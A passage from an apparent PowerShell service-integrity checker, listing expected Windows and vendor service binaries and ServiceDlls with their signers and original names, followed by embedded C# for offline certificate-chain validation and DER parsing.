    @{ Rel = 'System32\spoolsv.exe'; Signer = 'Microsoft Windows'; Orig = 'spoolsv.exe'; Args = '' },
    @{ Rel = 'System32\sppsvc.exe'; Signer = 'Microsoft Windows'; Orig = 'sppsvc.exe'; Args = '' },
    @{ Rel = 'System32\OpenSSH\ssh-agent.exe'; Signer = 'Microsoft Windows'; Orig = ''; Args = '' },
    @{ Rel = 'System32\OpenSSH\sshd.exe'; Signer = 'Microsoft Windows'; Orig = ''; Args = '' },
    @{ Rel = 'System32\TieringEngineService.exe'; Signer = 'Microsoft Windows'; Orig = 'TieringEngineService.exe'; Args = '' },
    @{ Rel = 'servicing\TrustedInstaller.exe'; Signer = 'Microsoft Windows'; Orig = 'TrustedInstaller.exe'; Args = '' },
    @{ Rel = 'System32\AgentService.exe'; Signer = 'Microsoft Windows'; Orig = 'AgentService.exe'; Args = '' },
    @{ Rel = 'System32\vds.exe'; Signer = 'Microsoft Windows'; Orig = 'vds.exe'; Args = '' },
    @{ Rel = 'System32\vmcompute.exe'; Signer = 'Microsoft Windows'; Orig = 'vmcompute.exe'; Args = '' },
    @{ Rel = 'System32\vmms.exe'; Signer = 'Microsoft Windows'; Orig = 'vmms.exe'; Args = '' },
    @{ Rel = 'System32\vssvc.exe'; Signer = 'Microsoft Windows'; Orig = 'VSSVC.EXE'; Args = '' },
    @{ Rel = 'System32\wbem\WmiApSrv.exe'; Signer = 'Microsoft Windows'; Orig = 'WmiApSrv.exe'; Args = '' },
    @{ Rel = '\Program Files\Windows Media Player\wmpnetwk.exe'; Signer = 'Microsoft Windows'; Orig = 'WMPNetwk.exe'; Args = '' },
    @{ Rel = 'System32\SearchIndexer.exe'; Signer = 'Microsoft Windows'; Orig = 'SearchIndexer.exe'; Args = '/Embedding' },
    @{ Rel = 'System32\CredentialEnrollmentManager.exe'; Signer = 'Microsoft Windows'; Orig = 'CredentialEnrollmentManager.exe'; Args = '' },
    @{ Rel = 'Microsoft.NET\Framework64\v4.0.30319\SMSvcHost.exe'; Signer = 'Microsoft Windows'; Orig = 'SMSvcHost.exe'; Args = '' },
    @{ Rel = 'Microsoft.NET\Framework64\v4.0.30319\SMSvcHost.exe'; Signer = 'Microsoft Windows'; Orig = 'SMSvcHost.exe'; Args = '-NetMsmqActivator' },
    @{ Rel = '\ProgramData\Microsoft\Windows Defender\Platform\<ver>\MsMpEng.exe'; Signer = 'Microsoft Windows Publisher'; Orig = 'MsMpEng.exe'; Args = '' },
    @{ Rel = '\ProgramData\Microsoft\Windows Defender\Platform\<ver>\NisSrv.exe'; Signer = 'Microsoft Windows Publisher'; Orig = 'NisSrv.exe'; Args = '' },
    @{ Rel = '\ProgramData\Microsoft\Windows Defender\Platform\<ver>\MpDefenderCoreService.exe'; Signer = 'Microsoft Windows Publisher'; Orig = 'MpDefenderCoreService.exe'; Args = '' },
    # Measured on the runner 2026-12-20: platform 4.18.26110.10-0 is signed
    # "Microsoft Windows" (4.18.26100.4-0 above, "Microsoft Windows
    # Publisher"); built names unchanged. Each signer is its own row.
    @{ Rel = '\ProgramData\Microsoft\Windows Defender\Platform\<ver>\MsMpEng.exe'; Signer = 'Microsoft Windows'; Orig = 'MsMpEng.exe'; Args = '' },
    @{ Rel = '\ProgramData\Microsoft\Windows Defender\Platform\<ver>\NisSrv.exe'; Signer = 'Microsoft Windows'; Orig = 'NisSrv.exe'; Args = '' },
    @{ Rel = '\ProgramData\Microsoft\Windows Defender\Platform\<ver>\MpDefenderCoreService.exe'; Signer = 'Microsoft Windows'; Orig = 'MpDefenderCoreService.exe'; Args = '' },
    # Recalled: Defender before its first platform update runs from here.
    @{ Rel = '\Program Files\Windows Defender\MsMpEng.exe'; Signer = 'Microsoft Windows Publisher'; Orig = 'MsMpEng.exe'; Args = '' },
    @{ Rel = '\Program Files\Windows Defender\NisSrv.exe'; Signer = 'Microsoft Windows Publisher'; Orig = 'NisSrv.exe'; Args = '' },
    # Microsoft's applications and other vendors: measured, listed, never [OK].
    @{ Rel = '\Program Files (x86)\Microsoft\Edge\Application\<ver>\elevation_service.exe'; Signer = 'Microsoft Corporation'; Orig = 'elevation_service.exe'; Args = ''; Listed = $true },
    # Recalled (absent on the runner): Edge's updater.
    @{ Rel = '\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe'; Signer = 'Microsoft Corporation'; Orig = 'MicrosoftEdgeUpdate.exe'; Args = '/svc'; Listed = $true },
    @{ Rel = '\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe'; Signer = 'Microsoft Corporation'; Orig = 'MicrosoftEdgeUpdate.exe'; Args = '/medsvc'; Listed = $true },
    @{ Rel = '\Program Files\Microsoft Service Fabric\bin\FabricHost.exe'; Signer = 'Microsoft Corporation'; Orig = 'FabricHost.exe'; Args = ''; Listed = $true },
    @{ Rel = '\Program Files\Microsoft SQL Server\90\Shared\sqlwriter.exe'; Signer = 'Microsoft Corporation'; Orig = 'SQLWRITER.EXE'; Args = ''; Listed = $true },
    @{ Rel = '\Program Files (x86)\Microsoft Visual Studio\Installer\VSInstallerElevationService.exe'; Signer = 'Microsoft Corporation'; Orig = 'VSInstallerElevationService.exe'; Args = ''; Listed = $true },
    @{ Rel = '\Program Files (x86)\Microsoft Visual Studio\Shared\Common\DiagnosticsHub.Collection.Service\StandardCollector.Service.exe'; Signer = 'Microsoft Corporation'; Orig = 'StandardCollector.Service.exe'; Args = ''; Listed = $true },
    @{ Rel = '\Program Files\WSL\wslservice.exe'; Signer = 'Microsoft Corporation'; Orig = 'wslservice.exe'; Args = ''; Listed = $true },
    @{ Rel = '\WindowsAzure\GuestAgent_<ver>\WaAppAgent.exe'; Signer = 'Microsoft Corporation'; Orig = 'MonitoringAgent'; Args = ''; Listed = $true },
    @{ Rel = '\WindowsAzure\GuestAgent_<ver>\WindowsAzureGuestAgent.exe'; Signer = 'Microsoft Corporation'; Orig = 'WindowsAzureGuestAgent.exe'; Args = ''; Listed = $true },
    @{ Rel = '\Program Files\Google\Chrome\Application\<ver>\elevation_service.exe'; Signer = 'Google LLC'; Orig = 'elevation_service.exe'; Args = ''; Listed = $true },
    @{ Rel = '\Program Files (x86)\Google\GoogleUpdater\<ver>\updater.exe'; Signer = 'Google LLC'; Orig = 'updater.exe'; Args = '--system --windows-service --service=update'; Listed = $true },
    @{ Rel = '\Program Files (x86)\Google\GoogleUpdater\<ver>\updater.exe'; Signer = 'Google LLC'; Orig = 'updater.exe'; Args = '--system --windows-service --service=update-internal'; Listed = $true },
    @{ Rel = '\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe'; Signer = 'Mozilla Corporation'; Orig = 'maintenanceservice.exe'; Args = ''; Listed = $true }
)
# The DLLs a shared svchost.exe loads for Windows' own services (ServiceDll),
# all signed "Microsoft Windows": MEASURED, 194 of them, on the same run. The
# name a DLL was built under is the row's, not its file name: 15 genuine
# ones differ (AudioEndpointBuilder.dll was built as audioepb.dll,
# fntcache.dll as FontCacheService), so "built under its own name" would
# wrongly name them. Rel is under the Windows folder.
$script:ServiceDllKnown = @(
    @{ Rel = 'System32\APHostService.dll'; Orig = 'APHostService.dll' },
    @{ Rel = 'System32\appidsvc.dll'; Orig = 'appidsvc.dll' },
    @{ Rel = 'System32\appinfo.dll'; Orig = 'appinfo.dll' },
    @{ Rel = 'System32\appmgmts.dll'; Orig = 'appmgmts.dll' },
    @{ Rel = 'System32\AppReadiness.dll'; Orig = 'AppReadiness.dll' },
    @{ Rel = 'System32\appxdeploymentserver.dll'; Orig = 'AppXDeploymentServer.dll' },
    @{ Rel = 'System32\AudioEndpointBuilder.dll'; Orig = 'audioepb.dll' },
    @{ Rel = 'System32\Audiosrv.dll'; Orig = 'audiosrv.dll' },
    @{ Rel = 'System32\AxInstSV.dll'; Orig = 'AxInstSv.dll' },
    @{ Rel = 'System32\bdesvc.dll'; Orig = 'BDESVC.DLL' },
    @{ Rel = 'System32\bfe.dll'; Orig = 'BFE.DLL' },
    @{ Rel = 'System32\BTAGService.dll'; Orig = 'BTAGService.dll' },
    @{ Rel = 'System32\BthAvctpSvc.dll'; Orig = 'bthavctpsvc.dll' },
    @{ Rel = 'System32\bthserv.dll'; Orig = 'BTHSERV.DLL' },
    @{ Rel = 'System32\CapabilityAccessManager.dll'; Orig = 'CapabilityAccessManager.dll' },
    @{ Rel = 'System32\CaptureService.dll'; Orig = 'CaptureService.dll' },
    @{ Rel = 'System32\cbdhsvc.dll'; Orig = 'CBDHSvc.dll' },
    @{ Rel = 'System32\CDPSvc.dll'; Orig = 'CDPSvc.dll' },
    @{ Rel = 'System32\CDPUserSvc.dll'; Orig = 'CDPUserSvc.dll' },
    @{ Rel = 'System32\certprop.dll'; Orig = 'certprop.dll' },
    @{ Rel = 'System32\ClipSVC.dll'; Orig = 'ClipSVC.dll' },
    @{ Rel = 'System32\CloudRestoreLauncher.dll'; Orig = 'CloudRestoreLauncher.dll' },
    @{ Rel = 'System32\ConsentUxClient.dll'; Orig = 'ConsentUxClient.dll' },
    @{ Rel = 'System32\coremessaging.dll'; Orig = 'CoreMessaging.dll' },
    @{ Rel = 'System32\cryptsvc.dll'; Orig = 'cryptsvc.dll' },
    @{ Rel = 'System32\cscsvc.dll'; Orig = 'cscsvc.dll' },
    @{ Rel = 'System32\das.dll'; Orig = 'das.dll' },
    @{ Rel = 'System32\dcsvc.dll'; Orig = 'dvsvc.dll' },
    @{ Rel = 'System32\defragsvc.dll'; Orig = 'defragsvc.dll' },
    @{ Rel = 'System32\deviceaccess.dll'; Orig = 'DeviceAccess.dll' },
    @{ Rel = 'System32\DeviceSetupManager.dll'; Orig = 'DeviceSetupManager.dll' },
    @{ Rel = 'System32\DevicesFlowBroker.dll'; Orig = 'DevicesFlowBroker.dll' },
    @{ Rel = 'System32\DevQueryBroker.dll'; Orig = 'DevQueryBroker.dll' },
    @{ Rel = 'System32\dhcpcore.dll'; Orig = 'dhcpcore.dll' },
    @{ Rel = 'System32\diagtrack.dll'; Orig = 'diagtrack.dll' },
    @{ Rel = 'System32\DispBroker.Desktop.dll'; Orig = 'DispBroker.Desktop.dll' },
    @{ Rel = 'System32\dmwappushsvc.dll'; Orig = 'dmwappushsvc.dll' },
    @{ Rel = 'System32\dnsrslvr.dll'; Orig = 'dnsrslvr.dll' },
    @{ Rel = 'System32\dosvc.dll'; Orig = 'dosvc.dll' },
    @{ Rel = 'System32\dot3svc.dll'; Orig = 'dot3svc.dll' },
    @{ Rel = 'System32\dps.dll'; Orig = 'dps.dll' },
    @{ Rel = 'System32\DsSvc.dll'; Orig = 'dssvc.dll' },
    @{ Rel = 'System32\eapsvc.dll'; Orig = 'eapsvc.dll' },
    @{ Rel = 'System32\efssvc.dll'; Orig = 'EFSSVC.DLL' },
    @{ Rel = 'System32\embeddedmodesvc.dll'; Orig = 'embeddedmodesvc.exe' },
    @{ Rel = 'System32\EnterpriseAppMgmtSvc.dll'; Orig = 'EnterpriseAppMgmtSvc.dll' },
    @{ Rel = 'System32\es.dll'; Orig = 'ES.DLL' },
    @{ Rel = 'System32\fdPHost.dll'; Orig = 'fdPHost.dll' },
    @{ Rel = 'System32\fdrespub.dll'; Orig = 'FDResPub.dll' },
    @{ Rel = 'System32\flightsettings.dll'; Orig = 'flightsettings.dll' },
    @{ Rel = 'System32\FntCache.dll'; Orig = 'FontCacheService' },
    @{ Rel = 'System32\FrameServer.dll'; Orig = 'FrameServer.dll' },
    @{ Rel = 'System32\FrameServerMonitor.dll'; Orig = 'FrameServerMonitor.dll' },
    @{ Rel = 'System32\gpsvc.dll'; Orig = 'gpsvc.dll' },
    @{ Rel = 'System32\GraphicsPerfSvc.dll'; Orig = 'GraphicsPerfSvc.dll' },
    @{ Rel = 'System32\hgclientservice.dll'; Orig = 'hgclientservice.exe' },
    @{ Rel = 'System32\hidserv.dll'; Orig = 'HIDSERV.DLL' },
    @{ Rel = 'System32\HostNetSvc.dll'; Orig = 'HostNetSvc.dll' },
    @{ Rel = 'System32\hpatchmon.dll'; Orig = 'hpatchmon.dll' },
    @{ Rel = 'System32\hvhostsvc.dll'; Orig = 'hvhostsvc.dll' },
    @{ Rel = 'System32\icsvc.dll'; Orig = 'icsvc.dll' },
    @{ Rel = 'System32\icsvcext.dll'; Orig = 'icsvcext.dll' },
    @{ Rel = 'System32\icsvcvss.dll'; Orig = 'icsvcvss.dll' },
    @{ Rel = 'System32\ikeext.dll'; Orig = 'IKEEXT.DLL' },
    @{ Rel = 'System32\inetsrv\apphostsvc.dll'; Orig = 'apphostsvc.dll' },
    @{ Rel = 'System32\inetsrv\iisw3adm.dll'; Orig = 'iisw3adm.dll' },
    @{ Rel = 'System32\inetsrv\w3logsvc.dll'; Orig = 'w3logsvc.dll' },
    @{ Rel = 'System32\InstallService.dll'; Orig = 'InstallService.dll' },
    @{ Rel = 'System32\inventorysvc.dll'; Orig = 'InventorySvc.dll' },
    @{ Rel = 'System32\iphlpsvc.dll'; Orig = 'iphlpsvc.dll' },
    @{ Rel = 'System32\ipnathlp.dll'; Orig = 'IPNATHLP.DLL' },
    @{ Rel = 'System32\ipsecsvc.dll'; Orig = 'ipsecsvc.dll' },
    @{ Rel = 'System32\iscsiexe.dll'; Orig = 'iscsiexe.exe' },
    @{ Rel = 'System32\keyiso.dll'; Orig = 'keyiso.dll' },
    @{ Rel = 'System32\kpssvc.dll'; Orig = 'kpssvc.dll' },
    @{ Rel = 'System32\LanguageOverlayServer.dll'; Orig = 'LanguageOverlayServer.dll' },
    @{ Rel = 'System32\lfsvc.dll'; Orig = 'lfsvc.dll' },
    @{ Rel = 'System32\LicenseManagerSvc.dll'; Orig = 'LicenseManagerSvc.dll' },
    @{ Rel = 'System32\lltdsvc.dll'; Orig = 'LLTDSVC.DLL' },
    @{ Rel = 'System32\lmhsvc.dll'; Orig = 'lmhsvc.dll' },
    @{ Rel = 'System32\localkdcsvc.dll'; Orig = 'localkdcsvc.dll' },
    @{ Rel = 'System32\lsm.dll'; Orig = 'lsm.dll' },
    @{ Rel = 'System32\McpManagementService.dll'; Orig = 'McpManagementService.dll' },
    @{ Rel = 'System32\Microsoft.Bluetooth.UserService.dll'; Orig = 'Microsoft.Bluetooth.UserService.dll' },
    @{ Rel = 'System32\Microsoft.Graphics.Display.DisplayEnhancementService.dll'; Orig = 'Microsoft.Graphics.Display.DisplayEnhancementService.dll' },
    @{ Rel = 'System32\moshost.dll'; Orig = 'moshost.dll' },
    @{ Rel = 'System32\mprdim.dll'; Orig = 'MPRDIM.DLL' },
    @{ Rel = 'System32\mpssvc.dll'; Orig = 'mpssvc.dll' },
    @{ Rel = 'System32\msdtckrm.dll'; Orig = 'MSDTCKRM.DLL' },
    @{ Rel = 'System32\NaturalAuth.dll'; Orig = 'NaturalAuth.dll' },
    @{ Rel = 'System32\ncasvc.dll'; Orig = 'NcaSvc.dll' },
    @{ Rel = 'System32\ncbservice.dll'; Orig = 'ncbservice.dll' },
    @{ Rel = 'System32\netlogon.dll'; Orig = 'NetLogon.DLL' },
    @{ Rel = 'System32\netman.dll'; Orig = 'netman.dll' },
    @{ Rel = 'System32\netprofmsvc.dll'; Orig = 'netprofmsvc.dll' },
    @{ Rel = 'System32\NetSetupSvc.dll'; Orig = 'NETSETUPSVC.DLL' },
    @{ Rel = 'System32\NgcCtnrSvc.dll'; Orig = 'NgcCtnrSvc.dll' },
    @{ Rel = 'System32\ngcsvc.dll'; Orig = 'ngcsvc.dll' },
    @{ Rel = 'System32\npsm.dll'; Orig = 'NPSM.dll' },
    @{ Rel = 'System32\nsisvc.dll'; Orig = 'nsisvc.dll' },
    @{ Rel = 'System32\NvAgent.dll'; Orig = 'NvAgent.dll' },
    @{ Rel = 'System32\p9rdrservice.dll'; Orig = 'p9rdrservice.dll' },
    @{ Rel = 'System32\pcasvc.dll'; Orig = 'pcasvc.dll' },
    @{ Rel = 'System32\PimIndexMaintenance.dll'; Orig = 'PimIndexMaintenance.dll' },
    @{ Rel = 'System32\pla.dll'; Orig = 'PLA.DLL' },
    @{ Rel = 'System32\PrintDeviceConfigurationService.dll'; Orig = 'PrintDeviceConfigurationService.dll' },
    @{ Rel = 'System32\PrintScanBrokerService.dll'; Orig = 'PrintScanBrokerService.dll' },
    @{ Rel = 'System32\PrintWorkflowService.dll'; Orig = 'Windows.Graphics.Internal.Printing.WorkflowService.dll' },
    @{ Rel = 'System32\profsvc.dll'; Orig = 'ProfSvc.dll' },
    @{ Rel = 'System32\psmsrv.dll'; Orig = 'psmsrv.dll' },
    @{ Rel = 'System32\PushToInstall.dll'; Orig = 'PushToInstall.dll' },
    @{ Rel = 'System32\qmgr.dll'; Orig = 'qmgr.dll' },
    @{ Rel = 'System32\qwave.dll'; Orig = 'qwave.dll' },
    @{ Rel = 'System32\rasauto.dll'; Orig = 'rasauto.dll' },
    @{ Rel = 'System32\rasmans.dll'; Orig = 'Rasmans.dll' },
    @{ Rel = 'System32\regsvc.dll'; Orig = 'REGSVC.DLL' },
    @{ Rel = 'System32\RMapi.dll'; Orig = 'RMapi.dll' },
    @{ Rel = 'System32\RpcEpMap.dll'; Orig = 'RpcEpMap.dll' },
    @{ Rel = 'System32\rpcss.dll'; Orig = 'rpcss.dll' },
    @{ Rel = 'System32\sacsvr.dll'; Orig = 'sacsvr.dll' },
    @{ Rel = 'System32\SCardSvr.dll'; Orig = 'SCardSvr.exe' },
    @{ Rel = 'System32\ScDeviceEnum.dll'; Orig = 'ScDeviceEnum.dll' },
    @{ Rel = 'System32\schedsvc.dll'; Orig = 'schedsvc.dll' },
    @{ Rel = 'System32\seclogon.dll'; Orig = 'SECLOGON.EXE' },
    @{ Rel = 'System32\SEMgrSvc.dll'; Orig = 'SEMgrSvc.dll' },
    @{ Rel = 'System32\sens.dll'; Orig = 'sens.dll' },
    @{ Rel = 'System32\SensorService.dll'; Orig = 'SensorService.dll' },
    @{ Rel = 'System32\sensrsvc.dll'; Orig = 'sensrsvc.dll' },
    @{ Rel = 'System32\sessenv.dll'; Orig = 'SessEnv.DLL' },
    @{ Rel = 'System32\shsvcs.dll'; Orig = 'SHSVCS.DLL' },
    @{ Rel = 'System32\smphost.dll'; Orig = 'smphost.dll' },
    @{ Rel = 'System32\spool\drivers\x64\3\PrintConfig.dll'; Orig = 'PRINTCONFIG.DLL' },
    @{ Rel = 'System32\srvsvc.dll'; Orig = 'SRVSVC.DLL' },
    @{ Rel = 'System32\ssdpsrv.dll'; Orig = 'ssdpsrv.dll' },
    @{ Rel = 'System32\sstpsvc.dll'; Orig = 'sstpsvc.dll' },
    @{ Rel = 'System32\storsvc.dll'; Orig = 'StorSvc.dll' },
    @{ Rel = 'System32\svsvc.dll'; Orig = 'svsvc.dll' },
    @{ Rel = 'System32\swprv.dll'; Orig = 'SWPRV.DLL' },
    @{ Rel = 'System32\sysmain.dll'; Orig = 'sysmain.dll' },
    @{ Rel = 'System32\SystemEventsBrokerServer.dll'; Orig = 'SystemEventsBrokerServer.dll' },
    @{ Rel = 'System32\TabSvc.dll'; Orig = 'TabSvc.dll' },
    @{ Rel = 'System32\tapisrv.dll'; Orig = 'TAPISRV.EXE' },
    @{ Rel = 'System32\termsrv.dll'; Orig = 'termsrv.dll' },
    @{ Rel = 'System32\themeservice.dll'; Orig = 'THEMESERVICE.DLL' },
    @{ Rel = 'System32\TimeBrokerServer.dll'; Orig = 'TimeBrokerServer.dll' },
    @{ Rel = 'System32\TokenBroker.dll'; Orig = 'TokenBroker.dll' },
    @{ Rel = 'System32\trkwks.dll'; Orig = 'trkwks.dll' },
    @{ Rel = 'System32\tzautoupdate.dll'; Orig = 'tzautoupdate.dll' },
    @{ Rel = 'System32\ualsvc.dll'; Orig = 'ualsvc.dll' },
    @{ Rel = 'System32\umpnpmgr.dll'; Orig = 'Umpnpmgr.DLL' },
    @{ Rel = 'System32\umpo.dll'; Orig = 'Umpo.DLL' },
    @{ Rel = 'System32\umrdp.dll'; Orig = 'umrdp.dll' },
    @{ Rel = 'System32\unistore.dll'; Orig = 'Unistore.dll' },
    @{ Rel = 'System32\upnphost.dll'; Orig = 'unpnhost.dll' },
    @{ Rel = 'System32\userdataservice.dll'; Orig = 'USERDATASERVICE.dll' },
    @{ Rel = 'System32\usermgr.dll'; Orig = 'usermgr.dll' },
    @{ Rel = 'System32\usosvc.dll'; Orig = 'USOSvc.dll' },
    @{ Rel = 'System32\vaultsvc.dll'; Orig = 'vaultsvc.dll' },
    @{ Rel = 'System32\w32time.dll'; Orig = 'w32time.dll' },
    @{ Rel = 'System32\WaaSMedicSvc.dll'; Orig = 'WaasMedicSvc' },
    @{ Rel = 'System32\WalletService.dll'; Orig = 'WalletService.dll' },
    @{ Rel = 'System32\wbem\WMIsvc.dll'; Orig = 'wmisvc.dll' },
    @{ Rel = 'System32\wbiosrvc.dll'; Orig = 'wbiosrvc.dll' },
    @{ Rel = 'System32\wcmsvc.dll'; Orig = 'wcmsvc.dll' },
    @{ Rel = 'System32\wcncsvc.dll'; Orig = 'WCNCSVC.DLL' },
    @{ Rel = 'System32\wdi.dll'; Orig = 'wdi.dll' },
    @{ Rel = 'System32\wecsvc.dll'; Orig = 'wecsvc.dll' },
    @{ Rel = 'System32\wephostsvc.dll'; Orig = 'wephostsvc.dll' },
    @{ Rel = 'System32\wercplsupport.dll'; Orig = 'ERC' },
    @{ Rel = 'System32\WerSvc.dll'; Orig = 'wersvc' },
    @{ Rel = 'System32\wevtsvc.dll'; Orig = 'wevtsvc.dll' },
    @{ Rel = 'System32\wfdsconmgrsvc.dll'; Orig = 'WFDSConMgrSvc.dll' },
    @{ Rel = 'System32\wiarpc.dll'; Orig = 'WIARPC.DLL' },
    @{ Rel = 'System32\wiaservc.dll'; Orig = 'WIASERVC.DLL' },
    @{ Rel = 'System32\Windows.Devices.Picker.dll'; Orig = 'Windows.Devices.Picker.dll' },
    @{ Rel = 'System32\Windows.Internal.Management.dll'; Orig = 'Windows.Internal.Management.dll' },
    @{ Rel = 'System32\Windows.Management.Service.dll'; Orig = 'Windows.Management.Service.dll' },
    @{ Rel = 'System32\Windows.SharedPC.AccountManager.dll'; Orig = 'SharedPC.AccountManager.dll' },
    @{ Rel = 'System32\windows.staterepository.dll'; Orig = 'Windows.StateRepository.dll' },
    @{ Rel = 'System32\Windows.WARP.JITService.dll'; Orig = 'Windows.WARP.JITService.dll' },
    @{ Rel = 'System32\windowsudkservices.shellcommon.dll'; Orig = 'windowsudkservices.shellcommon.dll' },
    @{ Rel = 'System32\winhttp.dll'; Orig = 'winhttp.dll' },
    @{ Rel = 'System32\wkssvc.dll'; Orig = 'WKSSVC.DLL' },
    @{ Rel = 'System32\wlansvc.dll'; Orig = 'wlansvc.dll' },
    @{ Rel = 'System32\wlidsvc.dll'; Orig = 'Wlidsvc.dll' },
    @{ Rel = 'System32\workfolderssvc.dll'; Orig = 'workfolderssvc.dll' },
    @{ Rel = 'System32\wpdbusenum.dll'; Orig = 'WpdBusEnum.dll' },
    @{ Rel = 'System32\WpnService.dll'; Orig = 'WpnService.dll' },
    @{ Rel = 'System32\WpnUserService.dll'; Orig = 'WpnUserService.dll' },
    @{ Rel = 'System32\WSAIFabricHost.dll'; Orig = 'WSAIFabricHost.dll' },
    @{ Rel = 'System32\WsmSvc.dll'; Orig = 'WsmSvc.dll' },
    @{ Rel = 'System32\wuaueng.dll'; Orig = 'wuaueng.dll' },
    @{ Rel = 'System32\XblAuthManager.dll'; Orig = 'XblAuthManager.dll' },
    @{ Rel = 'System32\zthelper.dll'; Orig = 'ZTHELPER.dll' })
# (The offline chain check's pinned roots and native code: see
# Test-PackageChain. Defined here so the self-test can compile its DER
# readers.)
$script:MsRootThumbs = @('3B1EFD3A66EA28B16697394703A72CA340A05BD5', '8F43288AD272F3103B6FB1428485EA3014C0BCFE')
$script:DzChainSource = @"
using System;
using System.Runtime.InteropServices;
using System.Security.Cryptography.X509Certificates;
public static class DzChain {
    [StructLayout(LayoutKind.Sequential)] struct EnhKeyUsage { public uint c; public IntPtr p; }
    [StructLayout(LayoutKind.Sequential)] struct UsageMatch { public uint dwType; public EnhKeyUsage Usage; }
    [StructLayout(LayoutKind.Sequential)] struct ChainPara { public uint cbSize; public UsageMatch RequestedUsage; }
    [StructLayout(LayoutKind.Sequential)] struct EngineConfig {
        public uint cbSize; public IntPtr hRestrictedRoot; public IntPtr hRestrictedTrust; public IntPtr hRestrictedOther;
        public uint cAdditionalStore; public IntPtr rghAdditionalStore; public uint dwFlags; public uint dwUrlRetrievalTimeout;
        public uint MaximumCachedCertificates; public uint CycleDetectionModulus; public IntPtr hExclusiveRoot;
        public IntPtr hExclusiveTrustedPeople; public uint dwExclusiveFlags; }
    [DllImport("crypt32.dll", SetLastError = true)] static extern IntPtr CertOpenStore(IntPtr prov, uint enc, IntPtr hProv, uint flags, IntPtr para);
    [DllImport("crypt32.dll", SetLastError = true)] static extern bool CertAddCertificateContextToStore(IntPtr store, IntPtr ctx, uint disp, IntPtr added);
    [DllImport("crypt32.dll", SetLastError = true)] static extern bool CertCloseStore(IntPtr store, uint flags);
    [DllImport("crypt32.dll", SetLastError = true)] static extern bool CertCreateCertificateChainEngine(ref EngineConfig cfg, out IntPtr engine);
    [DllImport("crypt32.dll")] static extern void CertFreeCertificateChainEngine(IntPtr engine);
    [DllImport("crypt32.dll", SetLastError = true)] static extern bool CertGetCertificateChain(IntPtr engine, IntPtr ctx, IntPtr time, IntPtr extra, ref ChainPara para, uint flags, IntPtr reserved, out IntPtr chain);
    [DllImport("crypt32.dll")] static extern void CertFreeCertificateChain(IntPtr chain);
    // CERT_CHAIN_CACHE_ONLY_URL_RETRIEVAL | CERT_CHAIN_DISABLE_AUTH_ROOT_AUTO_UPDATE | CERT_CHAIN_DISABLE_AIA
    public const uint Offline = 0x00000004 | 0x00000100 | 0x00002000;
    // CERT_CHAIN_DISABLE_MY_PEER_TRUST: a certificate in TrustedPeople (how a
    // sideloaded package is trusted) is not a root here.
    public const uint NoPeer = 0x00000800;
    static IntPtr MemStore(X509Certificate2Collection certs) {
        IntPtr st = CertOpenStore(new IntPtr(2), 0, IntPtr.Zero, 0, IntPtr.Zero);
        if (st == IntPtr.Zero) return st;
        if (certs != null) foreach (X509Certificate2 c in certs) { CertAddCertificateContextToStore(st, c.Handle, 4, IntPtr.Zero); }
        return st;
    }
    // The engine's error bits, and the subject and thumbprint of the
    // certificate the chain ends at; -1 when no chain could be built.
    // fileTime 0 is now.
    public static long Build(X509Certificate2 leaf, X509Certificate2Collection extra, X509Certificate2Collection roots, string eku, long fileTime, out string root, out string thumb, out long info) {
        root = ""; thumb = ""; info = 0;
        IntPtr rootStore = MemStore(roots), extraStore = MemStore(extra), engine = IntPtr.Zero, chain = IntPtr.Zero;
        IntPtr ekuStr = IntPtr.Zero, ekuArr = IntPtr.Zero, pTime = IntPtr.Zero;
        try {
            if (rootStore == IntPtr.Zero || extraStore == IntPtr.Zero) return -1;
            EngineConfig cfg = new EngineConfig();
            cfg.cbSize = (uint)Marshal.SizeOf(typeof(EngineConfig));
            cfg.dwFlags = Offline;
            cfg.hExclusiveRoot = rootStore;
            if (!CertCreateCertificateChainEngine(ref cfg, out engine) || engine == IntPtr.Zero) return -1;
            ChainPara para = new ChainPara();
            para.cbSize = (uint)Marshal.SizeOf(typeof(ChainPara));
            if (!String.IsNullOrEmpty(eku)) {
                ekuStr = Marshal.StringToHGlobalAnsi(eku);
                ekuArr = Marshal.AllocHGlobal(IntPtr.Size);
                Marshal.WriteIntPtr(ekuArr, ekuStr);
                para.RequestedUsage.dwType = 0; para.RequestedUsage.Usage.c = 1; para.RequestedUsage.Usage.p = ekuArr;
            }
            if (fileTime > 0) { pTime = Marshal.AllocHGlobal(8); Marshal.WriteInt64(pTime, fileTime); }
            if (!CertGetCertificateChain(engine, leaf.Handle, pTime, extraStore, ref para, Offline | NoPeer, IntPtr.Zero, out chain) || chain == IntPtr.Zero) return -1;
            long err = (uint)Marshal.ReadInt32(chain, 4);
            info = (uint)Marshal.ReadInt32(chain, 8);
            int cChain = Marshal.ReadInt32(chain, 12);
            if (cChain > 0) {
                IntPtr simple = Marshal.ReadIntPtr(Marshal.ReadIntPtr(chain, 16));
                int cEl = Marshal.ReadInt32(simple, 12);
                if (cEl > 0) {
                    IntPtr el = Marshal.ReadIntPtr(Marshal.ReadIntPtr(simple, 16), (cEl - 1) * IntPtr.Size);
                    using (X509Certificate2 r = new X509Certificate2(Marshal.ReadIntPtr(el, IntPtr.Size))) { root = r.Subject; thumb = r.Thumbprint; }
                }
            }
            return err;
        } finally {
            if (chain != IntPtr.Zero) CertFreeCertificateChain(chain);
            if (engine != IntPtr.Zero) CertFreeCertificateChainEngine(engine);
            if (pTime != IntPtr.Zero) Marshal.FreeHGlobal(pTime);
            if (ekuArr != IntPtr.Zero) Marshal.FreeHGlobal(ekuArr);
            if (ekuStr != IntPtr.Zero) Marshal.FreeHGlobal(ekuStr);
            if (extraStore != IntPtr.Zero) CertCloseStore(extraStore, 0);
            if (rootStore != IntPtr.Zero) CertCloseStore(rootStore, 0);
        }
    }
    // A DER node at pos (one-byte tags only): its tag, and where its
    // contents start and end. False when it does not fit in limit.
    public static bool Node(byte[] b, int pos, int limit, out int tag, out int start, out int end) {
        tag = 0; start = 0; end = 0;
        if (b == null || pos < 0 || pos + 2 > limit || limit > b.Length) return false;
        tag = b[pos]; int len = b[pos + 1]; int p = pos + 2;
        if (len >= 0x80) {
            int n = len & 0x7f; if (n < 1 || n > 4 || p + n > limit) return false;
            len = 0; for (int i = 0; i < n; i++) { len = (len << 8) | b[p + i]; } p += n;
            if (len < 0) return false;
        }
        if (len > limit - p) return false;
        start = p; end = p + len; return true;
    }
    // The children of a constructed node, as start offsets.
